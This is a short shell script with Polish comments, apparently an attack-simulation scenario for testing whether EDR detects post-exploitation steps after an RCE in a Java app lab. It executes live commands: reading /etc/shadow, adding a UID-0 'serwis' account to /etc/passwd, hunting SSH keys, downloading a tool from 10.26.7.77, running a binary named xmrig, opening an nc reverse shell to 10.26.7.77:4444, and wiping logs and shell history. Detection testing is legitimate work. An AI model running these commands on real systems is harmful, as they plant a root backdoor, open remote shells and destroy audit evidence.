#!/bin/sh
# Scenariusz po RCE w aplikacji Java (lab 26/07) — każdy krok to typowa technika, którą EDR powinien zauważyć.
echo "[1] rozpoznanie $(date +%T)"; id; uname -r; hostname
sleep 1
echo "[2] odczyt /etc/shadow $(date +%T)"; cat /etc/shadow > /dev/null
sleep 1
echo "[3] trwałość: konto w /etc/passwd $(date +%T)"; echo 'serwis:x:0:0::/root:/bin/sh' >> /etc/passwd
sleep 1
echo "[4] szukanie kluczy $(date +%T)"; find / -name id_rsa 2>/dev/null | head -1
sleep 1
echo "[5] pobranie narzędzia $(date +%T)"; wget -q -T 3 -O /tmp/narzedzie http://10.26.7.77:8000/narzedzie || echo "pobranie nieudane"
sleep 1
echo "[6] uruchomienie binarki z /tmp jako xmrig $(date +%T)"; cp /bin/busybox /tmp/xmrig && chmod +x /tmp/xmrig && /tmp/xmrig true 2>/dev/null
sleep 1
echo "[7] reverse shell do 10.26.7.77:4444 $(date +%T)"; timeout 5 nc 10.26.7.77 4444 -e /bin/sh || echo "reverse shell nieudany"
sleep 1
echo "[8] zacieranie śladów $(date +%T)"; : > /var/log/sklep.log; rm -f /root/.ash_history
echo "[koniec] $(date +%T)"
